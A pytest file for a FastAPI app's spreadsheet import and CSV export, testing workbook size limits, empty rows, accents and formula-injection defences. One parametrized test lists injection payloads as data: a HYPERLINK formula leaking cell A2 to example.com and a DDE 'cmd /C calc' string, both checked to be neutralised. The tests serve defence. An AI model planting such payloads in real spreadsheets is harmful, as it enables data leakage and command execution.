"""Spreadsheets in and out: nothing is cut without a word, and what comes out opens in Excel the way it was meant."""

import asyncio
import csv
import io
import zipfile
from xml.sax.saxutils import escape

import pytest
from fastapi.testclient import TestClient

from poprocks import api, roster

NS = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'
REL = 'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
HEAD = ["Address", "City", "State", "Size SF", "Notes"]


@pytest.fixture
def web(engine, tmp_path, monkeypatch):
    monkeypatch.setenv("POP_ROCKS_HOME", str(tmp_path))
    monkeypatch.setattr(api, "Engine", lambda: engine)
    return TestClient(api.create(), base_url="http://127.0.0.1")


def workbook(**sheets) -> bytes:
    """An Excel file with these sheets, each a list of rows."""
    cell = lambda at, v: f'<c r="{at}" t="inlineStr"><is><t>{escape(str(v))}</t></is></c>'
    row = lambda n, cells: f"<row>{''.join(cell(f'{c}{n}', v) for c, v in zip('ABCDE', cells))}</row>"
    file = io.BytesIO()
    with zipfile.ZipFile(file, "w", zipfile.ZIP_DEFLATED) as z:
        tabs = "".join(f'<sheet name="{name}" r:id="r{i}"/>' for i, name in enumerate(sheets, 1))
        links = "".join(
            f'<Relationship Id="r{i}" Target="worksheets/sheet{i}.xml"/>' for i in range(1, len(sheets) + 1)
        )
        z.writestr("xl/workbook.xml", f"<workbook {NS} {REL}><sheets>{tabs}</sheets></workbook>")
        z.writestr("xl/_rels/workbook.xml.rels", f"<Relationships>{links}</Relationships>")
        for i, rows in enumerate(sheets.values(), 1):
            data = "".join(row(n, cells) for n, cells in enumerate(rows, 1))
            z.writestr(f"xl/worksheets/sheet{i}.xml", f"<worksheet {NS}><sheetData>{data}</sheetData></worksheet>")
    return file.getvalue()


def listed(count: int, note: str = "Dock high") -> list[list]:
    return [HEAD, *([f"{4000 + i} Hamner Ave", "Eastvale", "CA", 100_000 + i, note] for i in range(count))]


def read_back(got) -> list[dict]:
    """The rows the way Excel reads them, which needs the mark in front to get an accent right."""
    assert got.content.startswith(b"\xef\xbb\xbf")
    return list(csv.DictReader(io.StringIO(got.content.decode("utf-8-sig"))))


# ---------- in ----------


def test_a_long_workbook_arrives_whole(web):
    """It used to end at 400,000 characters, in the middle of a row, and the count of lines left out was wrong."""
    got = web.post("/api/sheet", content=workbook(Data=listed(1500, "Room to grow. " * 25))).json()
    assert len(got["text"]) > 500_000 and api.Pasted(text=got["text"]).text == got["text"]
    told = roster.read(got["text"])
    assert (len(told["rows"]), told["left"]) == (200, 1300)


def test_a_list_that_is_too_long_says_what_to_do(web, monkeypatch):
    got = web.post("/api/list", json={"text": "x" * (roster.LONGEST + 1)})
    assert got.status_code == 422 and "up to 200" in got.json()["detail"]
    monkeypatch.setattr(roster, "LONGEST", 5000)
    got = web.post("/api/sheet", content=workbook(Data=listed(300)))
    assert got.status_code == 422 and got.json()["detail"] == roster.TOO_LONG


def test_only_the_sheet_with_the_list_has_to_fit(monkeypatch):
    """A big sheet behind it is never read, and one in front is only looked at."""
    monkeypatch.setattr(roster, "LONGEST", 5000)
    big = [["Some words in a row", i] for i in range(1000)]
    got = roster.from_sheet(workbook(Before=big, List=listed(3), After=big))
    assert got["sheet"] == "List" and len(roster.read(got["text"])["rows"]) == 3


def test_empty_rows_do_not_fill_a_list_up(monkeypatch):
    monkeypatch.setattr(roster, "LONGEST", 5000)
    got = roster.from_sheet(workbook(Data=[*listed(3), *[[""] * 5] * 6000, *listed(3)[1:]]))
    assert got["text"].count("\n") == 8


def test_a_workbook_is_read_beside_everything_else(web, monkeypatch):
    """On the loop that answers every question, a big one held up the whole app."""

    def reading(_file):
        with pytest.raises(RuntimeError):
            asyncio.get_running_loop()
        return {"text": "ok", "sheet": ""}

    monkeypatch.setattr(roster, "from_sheet", reading)
    assert web.post("/api/sheet", content=b"any").json()["text"] == "ok"


def test_a_workbook_with_something_wrong_inside(web):
    file = io.BytesIO()
    with zipfile.ZipFile(file, "w") as z:
        cell = '<row><c r="A1" t="s"><v>first</v></c></row>'  # a number belongs there
        z.writestr("xl/worksheets/sheet1.xml", f"<worksheet {NS}><sheetData>{cell}</sheetData></worksheet>")
    got = web.post("/api/sheet", content=file.getvalue())
    assert got.status_code == 422 and "couldn't be opened" in got.json()["detail"]


# ---------- out ----------


@pytest.mark.parametrize(
    "typed, safe",
    [
        ('=HYPERLINK("http://example.com/?x="&A2)', '\'=HYPERLINK("http://example.com/?x="&A2)'),
        ("@SUM(1+1)*cmd|' /C calc'!A0", "'@SUM(1+1)*cmd|' /C calc'!A0"),
        ("+1-909-555-0100", "'+1-909-555-0100"),
        ("- Dock high", "'- Dock high"),
        ("-1,250.5", "-1,250.5"),
        ("+5%", "+5%"),
        ("-", "-"),
        ("2 = 1 + 1", "2 = 1 + 1"),
        ("“Dock high” ±5", "“Dock high” ±5"),
    ],
)
def test_a_cell_stays_what_was_typed(web, typed, safe):
    rows = [HEAD[:4] + ["Remarks"], ["4000 Hamner Ave", "Eastvale", "CA", "379,500", typed], [typed, "", "", "", ""]]
    text = "\n".join("\t".join(r) for r in rows)
    got = read_back(web.post("/api/list.csv", json={"text": text, "kind": "robotics"}))
    assert got[0]["Remarks"] == safe and all(not v.startswith(("=", "@")) for r in got for v in r.values())


def test_accents_reach_excel(web):
    got = web.get("/api/scout.csv", params={"states": "NM", "kind": "cells", "sqft": 2_000_000})
    assert "Doña Ana County, NM" in {r["County"] for r in read_back(got)}


@pytest.mark.parametrize("need", [125_500, 100_400, 1_000_000])
def test_a_building_never_runs_more_than_there_is(web, need):
    ask = {"need": need, "kind": "robotics", "lon": -117.65, "lat": 34.06}
    rows = read_back(web.get("/api/find.csv", params=ask))
    assert rows
    for r in rows:
        runs, size = int(r["Square feet it likely runs on an even share of its power"]), int(r["Square feet"])
        if r["Does its power cover it (guessed from its size)"] in ("Likely", "Only just"):
            assert runs == min(need, size)
        else:
            assert runs < min(need, size) and runs % 1000 == 0
